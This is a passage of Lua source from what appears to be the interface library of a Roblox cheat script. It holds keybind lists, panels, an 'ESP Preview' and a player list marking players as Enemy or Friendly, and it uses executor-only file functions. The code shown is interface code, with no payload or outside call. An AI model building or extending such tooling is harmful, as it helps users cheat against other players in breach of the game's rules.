                    return tostring(Name) .. " " .. Key .. " - " .. tostring(Mode)
                end

                return tostring(Name) .. " - " .. tostring(Mode)
            end

            local Play = function(Object, Goal)
                TweenService:Create(Object, KeybindTweenInfo, Goal):Play()
            end

            local IsEnabled = function()
                local Flag = Library.Flags["Keybind List"]
                if type(Flag) == "boolean" then
                    return Flag
                end
                return Enabled
            end

            function KeybindList:UpdateSize(Rechecked)
                local List = Items["KeybindsList"].Instance
                local Widget = Items["Widget"].Instance

                if List.Parent ~= Library.Holder.Instance then
                    List.Parent = Library.Holder.Instance
                end

                if Widget.Parent ~= Library.Holder.Instance then
                    Widget.Parent = Library.Holder.Instance
                end

                local Active = 0
                for Index, Value in KeybindList.Keys do
                    if Value.Showing then
                        Active += 1
                    end
                end

                KeybindList.ActiveCount = Active

                local On = IsEnabled()

                Widget.Visible = On and Style == "Widget"
                List.Visible = On and Style == "Normal"

                local Title = Items["Title"].Instance
                local Width = Title.TextBounds.X + 8
                Title.Size = UDim2New(0, Title.TextBounds.X, 0, 14)

                local Y = 6
                local Count = 0

                for Index, Value in KeybindList.Keys do
                    if Value.Showing then
                        local RowHeight = 14
                        local Row = Value.Object.Instance

                        Row.Visible = true
                        Width = math.max(Width, Row.TextBounds.X + 8)

                        if Value.Fresh then
                            Value.Fresh = false
                            Row.Position = UDim2New(0, 8, 0, Y + 12)
                            Row.TextTransparency = 1
                        end

                        Play(Row, {
                            Position = UDim2New(0, 8, 0, Y),
                            Size = UDim2New(0, Row.TextBounds.X, 0, RowHeight),
                            TextTransparency = 0
                        })

                        Y += RowHeight + 4
                        Count += 1
                    end
                end

                if Count > 0 and not Rechecked then
                    task.spawn(function()
                        RunService.RenderStepped:Wait()
                        KeybindList:UpdateSize(true)
                    end)
                end

                if Count == 0 then Width = math.max(Width, 44) end
                local TargetHeight = Count > 0 and (Y + 5) or 16

                Items["Content"].Instance.Size = UDim2New(0, Width, 0, TargetHeight)

                Play(Items["Inline"].Instance, {Size = UDim2New(0, Width + 14, 0, TargetHeight)})
                Play(Items["KeybindsList"].Instance, {Size = UDim2New(0, Width + 34, 0, TargetHeight + 28)})
            end

            function KeybindList:SetVisibility(Bool)
                Enabled = Bool
                KeybindList:UpdateSize()
            end

            local LastRefresh = 0
            Library:Connect(RunService.Heartbeat, function()
                local List = Items["KeybindsList"].Instance
                local Widget = Items["Widget"].Instance

                if List.Parent ~= Library.Holder.Instance then
                    List.Parent = Library.Holder.Instance
                end

                if Widget.Parent ~= Library.Holder.Instance then
                    Widget.Parent = Library.Holder.Instance
                end

                local On = IsEnabled()
                local NormalOn = On and Style == "Normal"
                local WidgetOn = On and Style == "Widget"

                if List.Visible ~= NormalOn then
                    List.Visible = NormalOn
                end

                if Widget.Visible ~= WidgetOn then
                    Widget.Visible = WidgetOn
                end

                if NormalOn and os.clock() - LastRefresh > 1 then
                    LastRefresh = os.clock()
                    KeybindList:UpdateSize(true)
                end
            end)

            function KeybindList:SetStyle(Name)
                Style = (Name == "Widget" or Name == "Text") and "Widget" or "Normal"
                KeybindList.Style = Style
                KeybindList:UpdateSize()
            end

            function KeybindList:Add(Name, Mode)
                local NewKeyText = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Content"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = FormatKeyText(Name, Mode, ""),
                    TextSize = 12,
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    Size = UDim2New(0, 0, 0, 14),
                    Position = UDim2New(0, -8, 0, 6),
                    TextTransparency = 1,
                    Visible = false,
                    TextYAlignment = Enum.TextYAlignment.Center,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                local WidgetRow = Instances:Create("Frame", {
                    Parent = Items["Widget"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    Size = UDim2New(1, 0, 0, 18),
                    Visible = false,
                    ZIndex = 300
                })

                local WidgetText = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = WidgetRow.Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    TextStrokeColor3 = FromRGB(0, 0, 0),
                    TextStrokeTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = FormatKeyText(Name, Mode, ""),
                    TextSize = 14,
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    Size = UDim2New(1, 0, 1, 0),
                    Position = UDim2New(0, 0, 0, 14),
                    TextTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Center,
                    TextYAlignment = Enum.TextYAlignment.Center,
                    ZIndex = 301,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                local WidgetScale = Instances:Create("UIScale", {
                    Parent = WidgetText.Instance,
                    Name = "\0",
                    Scale = 0.8
                })

                local NewKey = {
                    Object = NewKeyText,
                    Showing = false
                }

                TableInsert(KeybindList.Keys, NewKey)

                function NewKey:SetText(NewName, NewMode, NewKeyName)
                    local Formatted = FormatKeyText(NewName, NewMode, NewKeyName)

                    NewKeyText.Instance.Text = Formatted
                    WidgetText.Instance.Text = Formatted

                    if NewKey.Showing then
                        task.defer(function()
                            KeybindList:UpdateSize()
                        end)
                    end
                end

                function NewKey:Set(Bool)
                    Bool = Bool and true or false

                    if NewKey.Showing == Bool then
                        return
                    end

                    NewKey.Showing = Bool

                    if Bool then
                        NewKeyText.Instance.Visible = true
                        NewKeyText.Instance.TextTransparency = 1
                        NewKey.Fresh = true

                        WidgetRow.Instance.Visible = true
                        WidgetText.Instance.Position = UDim2New(0, 0, 0, 14)
                        WidgetText.Instance.TextTransparency = 1
                        Library:AddTextOutline(WidgetText.Instance, 1)
                        WidgetScale.Instance.Scale = 0.8

                        TweenService:Create(WidgetText.Instance, WidgetIn, {
                            Position = UDim2New(0, 0, 0, 0),
                            TextTransparency = 0
                        }):Play()
                        TweenService:Create(Library:AddTextOutline(WidgetText.Instance, 1), WidgetIn, {Transparency = 0.6}):Play()
                        TweenService:Create(WidgetScale.Instance, WidgetPopIn, {Scale = 1}):Play()

                        KeybindList:UpdateSize()
                    else

                        NewKey.Fresh = false
                        Play(NewKeyText.Instance, {
                            Position = UDim2New(0, 8, 0, NewKeyText.Instance.Position.Y.Offset + 12),
                            TextTransparency = 1
                        })

                        TweenService:Create(WidgetText.Instance, WidgetOut, {
                            Position = UDim2New(0, 0, 0, 14),
                            TextTransparency = 1
                        }):Play()
                        TweenService:Create(Library:AddTextOutline(WidgetText.Instance, 1), WidgetOut, {Transparency = 1}):Play()
                        TweenService:Create(WidgetScale.Instance, WidgetPopOut, {Scale = 0.8}):Play()

                        KeybindList:UpdateSize()

                        task.delay(KeybindTweenInfo.Time, function()
                            if not NewKey.Showing then
                                NewKeyText.Instance.Visible = false
                            end
                        end)

                        task.delay(WidgetOut.Time + 0.05, function()
                            if not NewKey.Showing then
                                WidgetRow.Instance.Visible = false
                            end
                        end)
                    end
                end

                return NewKey
            end

            KeybindList:UpdateSize()

            KeybindList.Items = Items
            return KeybindList
        end

        Library.OutlineTexts = function(self, Root)
            for _, Object in Root:GetDescendants() do
                if Object:IsA("TextLabel") then
                    Library:AddTextOutline(Object, 0.35)
                end
            end
        end

        local ActiveFades = setmetatable({ }, {__mode = "k"})

        Library.FadeContent = function(self, Root, Duration)
            Duration = Duration or 0.10
            local Info = TweenInfo.new(Duration, Enum.EasingStyle.Linear, Enum.EasingDirection.Out)
            local Touched = { }

            for _, Object in Root:GetDescendants() do
                local Properties = Tween:GetProperty(Object)

                if not Properties then
                    continue
                end

                local Original = ActiveFades[Object]

                if not Original then
                    Original = { }
                    for _, Property in Properties do
                        Original[Property] = Object[Property]
                    end
                    ActiveFades[Object] = Original
                    TableInsert(Touched, Object)
                end

                local Goal = { }
                for Property, Value in Original do
                    if Value < 1 then
                        Object[Property] = 1
                        Goal[Property] = Value
                    end
                end

                if next(Goal) then
                    TweenService:Create(Object, Info, Goal):Play()
                end
            end

            task.delay(Duration + 0.05, function()
                for _, Object in Touched do
                    ActiveFades[Object] = nil
                end
            end)
        end

        Library.ZRaised = setmetatable({ }, {__mode = "k"})
        Library.RaiseZ = function(self, Root, Amount)
            Root = Root.Instance or Root
            Amount = Amount or 50

            if Library.ZRaised[Root] then
                return
            end
            Library.ZRaised[Root] = true

            local Done = setmetatable({ }, {__mode = "k"})
            local Raise = function(Object)
                if Done[Object] or not Object:IsA("GuiObject") then
                    return
                end
                Done[Object] = true
                Object.ZIndex = Object.ZIndex + Amount
            end

            Raise(Root)
            for _, Object in Root:GetDescendants() do
                Raise(Object)
            end

            Library:Connect(Root.DescendantAdded, function(Object)
                task.defer(Raise, Object)
            end)
        end

        Library.CreatePanel = function(self, Title, Width, Position, AnchorPoint, MinSize, NoResize)
            local Items = { } do
                Items["Panel"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Background"},
                    Parent = Library.Holder.Instance,
                    Name = "\0",
                    Size = UDim2New(0, Width, 0, 0),
                    Position = Position,
                    AnchorPoint = AnchorPoint or Vector2New(0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    ClipsDescendants = true,
                    AutomaticSize = Enum.AutomaticSize.Y,
                    BackgroundColor3 = Library.Theme["Background"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Panel"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Panel"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Items["Top"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Inline"},
                    Parent = Items["Panel"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 25),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Inline"]
                })

                Items["Liner"] = Instances:Create("Frame", {
                    Parent = Items["Top"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0, 0),
                    Position = UDim2New(0, 0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 2),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Accent"]
                })  Items["Liner"]:AddToTheme({BackgroundColor3 = "Accent"})

                Instances:Create("ImageLabel", {
                    Parent = Items["Liner"].Instance,
                    Name = "\0",
                    ImageColor3 = Library.Theme["Glow"],
                    ScaleType = Enum.ScaleType.Slice,
                    ImageTransparency = Library.GlowTransparency,
                    Size = UDim2New(1, 25, 1, 25),
                    AnchorPoint = Vector2New(0.5, 0.5),
                    Image = "http://www.roblox.com/asset/?id=18245826428",
                    BackgroundTransparency = 1,
                    Position = UDim2New(0.5, 0, 0.5, 0),
                    BorderSizePixel = 0,
                    SliceCenter = Rect.new(Vector2.new(21, 21), Vector2.new(79, 79)),
                    Theme = {ImageColor3 = "Glow"}
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Accent"},
                    Parent = Items["Top"].Instance,
                    Name = "\0",
                    FontFace = Library.TitleFont or Library.MenuFont,
                    TextColor3 = Library.Theme["Accent"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Title,
                    AnchorPoint = Vector2New(0, 0.5),
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 0, 0.5, 1),
                    Size = UDim2New(1, 0, 1, 0),
                    BorderSizePixel = 0,
                    TextSize = 11,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("Frame", {
                    Parent = Items["Top"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0, 1),
                    Position = UDim2New(0, 0, 1, 0),
                    Size = UDim2New(1, 0, 0, 1),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Outline"],
                    Theme = {BackgroundColor3 = "Outline"}
                })

                Items["Content"] = Instances:Create("Frame", {
                    Parent = Items["Panel"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 0, 0, 25),
                    Size = UDim2New(1, 0, 0, 0),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.Y,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Content"].Instance,
                    Name = "\0",
                    PaddingBottom = UDimNew(0, 8),
                    PaddingTop = UDimNew(0, 6),
                    PaddingLeft = UDimNew(0, 8),
                    PaddingRight = UDimNew(0, 8)
                })
            end

            Library:RaiseZ(Items["Panel"], 50)

            Items["Panel"]:MakeDraggable()
            if not NoResize then
                Items["Panel"]:MakeResizeable(MinSize or Vector2New(110, 45), Vector2New(9999, 9999), {Thickness = 4})
            end

            do
                local PanelInstance = Items["Panel"].Instance
                local PanelInfo = TweenInfo.new(0.55, Enum.EasingStyle.Exponential, Enum.EasingDirection.Out)

                Library:Connect(PanelInstance:GetPropertyChangedSignal("Visible"), function()
                    if not PanelInstance.Visible then
                        return
                    end

                    local Target = PanelInstance.Position
                    local OriginalTransparency = PanelInstance.BackgroundTransparency

                    PanelInstance.Position = UDim2New(Target.X.Scale, Target.X.Offset, Target.Y.Scale, Target.Y.Offset - 14)
                    PanelInstance.BackgroundTransparency = 1

                    Library:FadeContent(PanelInstance, 0.35)

                    TweenService:Create(PanelInstance, PanelInfo, {
                        Position = Target,
                        BackgroundTransparency = OriginalTransparency
                    }):Play()
                end)
            end

            Library.Panels = Library.Panels or { }
            Library.Panels[Title] = Items
            return Items
        end

        Library.EspPreview = function(self, StageWidth, StageHeight)
            local Preview = { OnVisibility = nil }

            local DummyScale = 1
            local PanelScale = Library.PreviewPanelScale or 1.22
            local PanelW = MathFloor(StageWidth * PanelScale)
            local PanelH = MathFloor(StageHeight * PanelScale)

            local Items = Library:CreatePanel("ESP Preview", PanelW + 16, UDim2New(0.014, 0, 0.18, 0), nil, nil, true) do
                Items["Panel"].Instance.Visible = false

                Items["Stage"] = Instances:Create("Frame", {
                    Parent = Items["Content"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, PanelH),
                    BorderSizePixel = 0,
                    ClipsDescendants = true,
                    BackgroundColor3 = FromRGB(13, 14, 19)
                })

                Items["Canvas"] = Instances:Create("Frame", {
                    Parent = Items["Stage"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0.5, 0.5),
                    Position = UDim2New(0.5, 0, 0.5, 0),
                    Size = UDim2New(0, StageWidth, 0, StageHeight),
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    ClipsDescendants = false,
                    BackgroundColor3 = FromRGB(12, 12, 12)
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Stage"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Stage"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })
            end

            Preview.Items = Items
            Preview.Stage = Items["Canvas"].Instance
            Preview.Font = Library.MenuFont
            Preview.TextSize = 12

            Preview.Wanted = false
            Preview.Shown = false

            function Preview:Dock(Parent)
                local Stage = Items["Stage"].Instance
                local Canvas = Preview.Stage
                Preview.Docked = true
                Items["Panel"].Instance.Visible = false

                Stage.Parent = Parent
                Stage.Position = UDim2New(0, 0, 0, 0)
                Stage.Size = UDim2New(1, 0, 0, Canvas.Size.Y.Offset + 2)

                task.delay(0.25, function()
                    for _, Object in { Stage, table.unpack(Stage:GetDescendants()) } do
                        if Object:IsA("GuiObject") then
                            Object.ZIndex = Object.ZIndex - 48
                        end
                    end
                end)
            end

            function Preview:Apply()
                if Preview.Docked then
                    Items["Panel"].Instance.Visible = false
                    return
                end
                local Show = Preview.Wanted and Library.MenuOpen ~= false
                Items["Panel"].Instance.Visible = Show
                if Show ~= Preview.Shown then
                    Preview.Shown = Show
                    if Preview.OnVisibility then
                        Library:SafeCall(Preview.OnVisibility, Show)
                    end
                end
            end

            function Preview:SetVisibility(Bool)
                Preview.Wanted = Bool
                Preview:Apply()
            end

            Library.PreviewObj = Preview
            return Preview
        end

        Library.PlayerList = function(self)
            getgenv().PlayerPriority = getgenv().PlayerPriority or { }
            local Priority = getgenv().PlayerPriority

            local PlayerList = { Selected = nil, Filter = "" }

            local PrioColors = {
                Neutral = nil,
                Friendly = FromRGB(110, 200, 255),
                Enemy = FromRGB(255, 60, 60),
                Local = FromRGB(80, 110, 255)
            }
            local Options = { "Enemy", "Friendly", "Neutral" }

            local PrioOf = function(Plr)
                if Plr == LocalPlayer then
                    return "Local"
                end
                return Priority[Plr.UserId] or "Neutral"
            end

            local Items = { }
            Items["Holder"] = Instances:Create("Frame", {
                Parent = Library.UnusedHolder.Instance,
                Name = "\0",
                BackgroundTransparency = 1,
                BorderColor3 = FromRGB(0, 0, 0),
                Size = UDim2New(1, 0, 1, 0),
                BorderSizePixel = 0,
                BackgroundColor3 = FromRGB(255, 255, 255)
            })

            local FakePage = setmetatable({
                Window = nil,
                Items = { PageContent = Items["Holder"] },
                SubPages = { }
            }, Library.Pages)

            local Section = Library.Pages.Section(FakePage, {Name = "Player list"})

            do
                local Title = Section.Items["Text"].Instance
                Title.TextStrokeTransparency = 1
                local Pad = Title:FindFirstChildOfClass("UIPadding")
                if Pad then
                    Pad.PaddingLeft = UDimNew(0, 7)
                    Pad.PaddingRight = UDimNew(0, 7)
                end
            end

            local ElementsHolder = Section.Items["ElementsHolder"].Instance

            local ListItems = { } do
                ListItems["List"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Background"},
                    Parent = ElementsHolder,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 270),
                    BorderSizePixel = 0,
                    ClipsDescendants = true,
                    BackgroundColor3 = Library.Theme["Background"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = ListItems["List"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = ListItems["List"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                ListItems["Scroll"] = Instances:Create("ScrollingFrame", {
                    Parent = ListItems["List"].Instance,
                    Name = "\0",
                    Active = true,
                    AutomaticCanvasSize = Enum.AutomaticSize.Y,
                    BorderSizePixel = 0,
                    CanvasSize = UDim2New(0, 0, 0, 0),
                    ScrollBarImageColor3 = Library.Theme["Accent"],
                    MidImage = "rbxassetid://81680855285439",
                    TopImage = "rbxassetid://81680855285439",
                    BottomImage = "rbxassetid://81680855285439",
                    BorderColor3 = FromRGB(0, 0, 0),
                    ScrollBarThickness = 2,
                    Size = UDim2New(1, 0, 1, 0),
                    BackgroundTransparency = 1,
                    BackgroundColor3 = FromRGB(255, 255, 255),
                    Theme = {ScrollBarImageColor3 = "Accent"}
                })

                Instances:Create("UIListLayout", {
                    Parent = ListItems["Scroll"].Instance,
                    Name = "\0",
                    Padding = UDimNew(0, 0),
                    SortOrder = Enum.SortOrder.LayoutOrder
                })

                Instances:Create("UIPadding", {
                    Parent = ListItems["Scroll"].Instance,
                    Name = "\0",
                    PaddingTop = UDimNew(0, 4),
                    PaddingBottom = UDimNew(0, 4)
                })
            end

            local FitSection = function()
                local ContentH = Section.Items["Outline"].Instance.AbsoluteSize.Y
                if ContentH <= 0 then
                    return
                end

                local List = ListItems["List"].Instance
                local Other = ElementsHolder.AbsoluteSize.Y - List.AbsoluteSize.Y
                local ListH = math.max(80, ContentH - 34 - (Library.SectionHeader - 6) - Other)

                if math.abs(List.Size.Y.Offset - ListH) > 0.5 then
                    List.Size = UDim2New(1, 0, 0, ListH)
                end
            end
            Library:Connect(ElementsHolder:GetPropertyChangedSignal("AbsoluteSize"), FitSection)
            Library:Connect(Section.Items["Outline"].Instance:GetPropertyChangedSignal("AbsoluteSize"), FitSection)

            local Search = Section:Textbox({
                Placeholder = "Type here...",
                Finished = false,
                Callback = function(Value)
                    PlayerList.Filter = tostring(Value or "")
                    PlayerList:Refresh()
                end
            })

            local InfoRow = Instance.new("Frame")
            InfoRow.BackgroundTransparency = 1
            InfoRow.Size = UDim2New(1, 0, 0, 52)
            InfoRow.Parent = ElementsHolder

            local Avatar = Instance.new("ImageLabel")
            Avatar.Size = UDim2FromOffset(50, 50)
            Avatar.Position = UDim2FromOffset(1, 1)
            Avatar.BackgroundColor3 = Library.Theme["Background"]
            Avatar.BorderSizePixel = 0
            Avatar.Image = Library.NoTargetImage or ""
            Avatar.Parent = InfoRow

            local AvatarStroke = Instance.new("UIStroke")
            AvatarStroke.Color = Library.Theme["Outline"]
            AvatarStroke.Parent = Avatar

            local InfoText = function(Order, Text)
                local Label = Instance.new("TextLabel")
                Label.BackgroundTransparency = 1
                Label.Position = UDim2FromOffset(60, (Order - 1) * 17)
                Label.Size = UDim2New(1, -60, 0, 17)
                Label.FontFace = Library.MenuFont
                Label.TextSize = 12
                Label.TextColor3 = Library.Theme["Text"]
                Label.TextXAlignment = Enum.TextXAlignment.Left
                Label.TextTruncate = Enum.TextTruncate.AtEnd
                Label.Text = Text
                Label.Parent = InfoRow
                return { SetText = function(_, New) Label.Text = New end }
            end

            local NameLabel = InfoText(1, "Name: ??")
            local DisplayLabel = InfoText(2, "Display Name: ??")
            local IdLabel = InfoText(3, "User Id: ??")

            local Updating = false
            local PriorityDropdown
            PriorityDropdown = Section:Dropdown({
                Name = "Priority",
                Items = Options,
                Default = "Neutral",
                Multi = false,
                Callback = function(Value)
                    if Updating then
                        return
                    end

                    local Plr = PlayerList.Selected
                    if type(Value) == "table" then
                        Value = Value[1]
                    end

                    if not Plr or Plr == LocalPlayer or not Value then
                        return
                    end

                    Priority[Plr.UserId] = (Value ~= "Neutral") and Value or nil
                    PlayerList:UpdateRow(Plr)
                end
            })

            local Rows = { }

            local SetDropdown = function(Plr)
                Updating = true
                pcall(function()
                    if Plr == LocalPlayer then
                        PriorityDropdown:Refresh({"Local"})
                        PriorityDropdown:Set("Local")
                    else
                        PriorityDropdown:Refresh(Options)
                        PriorityDropdown:Set(Plr and PrioOf(Plr) or "Neutral")
                    end
                end)
                Updating = false
            end

            function PlayerList:UpdateRow(Plr)
                local Row = Rows[Plr]
                if not Row then
                    return
                end

                local Prio = PrioOf(Plr)
                Row.Prio.Instance.Text = Prio

                local Color = PrioColors[Prio]
                for _, Label in { Row.Name, Row.Prio } do
                    if Color then
                        Label:ChangeItemTheme({TextColor3 = function() return Color end})
                        Label.Instance.TextColor3 = Color
                    else
                        Label:ChangeItemTheme({TextColor3 = "Text"})
                        Label.Instance.TextColor3 = Library.Theme["Text"]
                    end
                end

                Row.Button.Instance.BackgroundTransparency = (PlayerList.Selected == Plr) and 0 or 1
            end

            function PlayerList:Select(Plr)
                local Previous = PlayerList.Selected
                PlayerList.Selected = Plr

                if Previous then
                    PlayerList:UpdateRow(Previous)
                end

                if Plr then
                    PlayerList:UpdateRow(Plr)
                end

                NameLabel:SetText("Name: " .. (Plr and Plr.Name or "??"))
                DisplayLabel:SetText("Display Name: " .. (Plr and Plr.DisplayName or "??"))
                IdLabel:SetText("User Id: " .. (Plr and tostring(Plr.UserId) or "??"))

                Avatar.Image = Plr and StringFormat("rbxthumb://type=AvatarHeadShot&id=%d&w=100&h=100", Plr.UserId) or (Library.NoTargetImage or "")

                SetDropdown(Plr)
            end

            local AddRow = function(Plr, Order)
                local Row = { }

                Row.Button = Instances:Create("TextButton", {
                    Theme = {BackgroundColor3 = "Element"},
                    Parent = ListItems["Scroll"].Instance,
                    Name = "\0",
                    AutoButtonColor = false,
                    Text = "",
                    Active = false,
                    Selectable = false,
                    BorderColor3 = FromRGB(0, 0, 0),
                    BackgroundTransparency = 1,
                    Size = UDim2New(1, -4, 0, 30),
                    LayoutOrder = Order,
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Element"]
                })

                Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Border"},
                    Parent = Row.Button.Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0, 1),
                    Position = UDim2New(0, 0, 1, 0),
                    Size = UDim2New(1, 0, 0, 1),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Border"]
                })

                for _, Scale in {1} do
                    Instances:Create("Frame", {
                        Theme = {BackgroundColor3 = "Border"},
                        Parent = Row.Button.Instance,
                        Name = "\0",
                        Position = UDim2New(Scale, -80, 0, 0),
                        Size = UDim2New(0, 1, 1, 0),
                        BorderSizePixel = 0,
                        BackgroundColor3 = Library.Theme["Border"]
                    })
                end

                Row.Name = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Row.Button.Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Plr.Name,
                    TextStrokeColor3 = FromRGB(0, 0, 0),
                    TextStrokeTransparency = 0.35,
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 12, 0, 0),
                    Size = UDim2New(1, -96, 1, 0),
                    BorderSizePixel = 0,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextTruncate = Enum.TextTruncate.AtEnd,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Row.Prio = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Row.Button.Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "Neutral",
                    TextStrokeColor3 = FromRGB(0, 0, 0),
                    TextStrokeTransparency = 0.35,
                    BackgroundTransparency = 1,
                    Position = UDim2New(1, -74, 0, 0),
                    Size = UDim2New(0, 72, 1, 0),
                    BorderSizePixel = 0,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Row.Button:Connect("MouseButton1Down", function()
                    PlayerList:Select(Plr)
                end)

                Rows[Plr] = Row
                PlayerList:UpdateRow(Plr)
            end

            function PlayerList:Refresh()
                for Plr, Row in Rows do
                    Row.Button:Clean()
                end
                Rows = { }

                local List = Players:GetPlayers()
                table.sort(List, function(A, B)
                    if A == LocalPlayer then return true end
                    if B == LocalPlayer then return false end
                    return A.Name:lower() < B.Name:lower()
                end)

                local Filter = PlayerList.Filter:lower()
                local Order = 0

                for _, Plr in List do
                    if Filter == "" or Plr.Name:lower():find(Filter, 1, true) or Plr.DisplayName:lower():find(Filter, 1, true) then
                        Order += 1
                        AddRow(Plr, Order)
                    end
                end
            end

            function PlayerList:Attach(Target)
                local Content = Target and Target.Items and Target.Items["PageContent"]
                if not Content then
                    return false
                end

                Section.Items["Outline"].Instance.Parent = Content.Instance
                PlayerList.Page = Target

                task.defer(function()
                    PlayerList:Refresh()
                    FitSection()
                end)
                return true
            end

            function PlayerList:Apply()
                FitSection()
                PlayerList:Refresh()
            end

            Library:Connect(Players.PlayerAdded, function()
                PlayerList:Refresh()
            end)

            Library:Connect(Players.PlayerRemoving, function(Plr)
                if PlayerList.Selected == Plr then
                    PlayerList:Select(nil)
                end
                task.defer(function()
                    PlayerList:Refresh()
                end)
            end)

            Library:OutlineTexts(Items["Holder"].Instance)
            Section.Items["Text"].Instance.TextStrokeTransparency = 1

            PlayerList:Refresh()
            FitSection()

            Library.PlayerListObj = PlayerList

            return PlayerList
        end

        Library.PlaytimePath = Library.Folders.Data .. "/playtime.json"
        Library.PlaytimeData = { }
        Library.PlaytimeKey = tostring(game.GameId ~= 0 and game.GameId or game.PlaceId)

        do
            local Ok, Data = pcall(function()
                if isfile(Library.PlaytimePath) then
                    return HttpService:JSONDecode(readfile(Library.PlaytimePath))
                end
            end)

            if Ok and type(Data) == "table" then
                Library.PlaytimeData = Data
            end
        end

        Library.PlaytimeSave = function()
            pcall(function()
                writefile(Library.PlaytimePath, HttpService:JSONEncode(Library.PlaytimeData))
            end)
        end

        Library.GetPlaytime = function(self, Player)
            local Game = Library.PlaytimeData[Library.PlaytimeKey]
            return Game and Game[tostring(Player.UserId)] or 0
        end

        Library.FormatDuration = function(self, Seconds)
            Seconds = MathFloor(Seconds)
            if Seconds < 60 then
                return StringFormat("%ds", Seconds)
            elseif Seconds < 3600 then
                return StringFormat("%dm %02ds", MathFloor(Seconds / 60), Seconds % 60)
            end
            return StringFormat("%dh %02dm", MathFloor(Seconds / 3600), MathFloor((Seconds % 3600) / 60))
        end

        Library:Thread(function()
            local Last, Saved = os.clock(), os.clock()

            while true do
                task.wait(1)

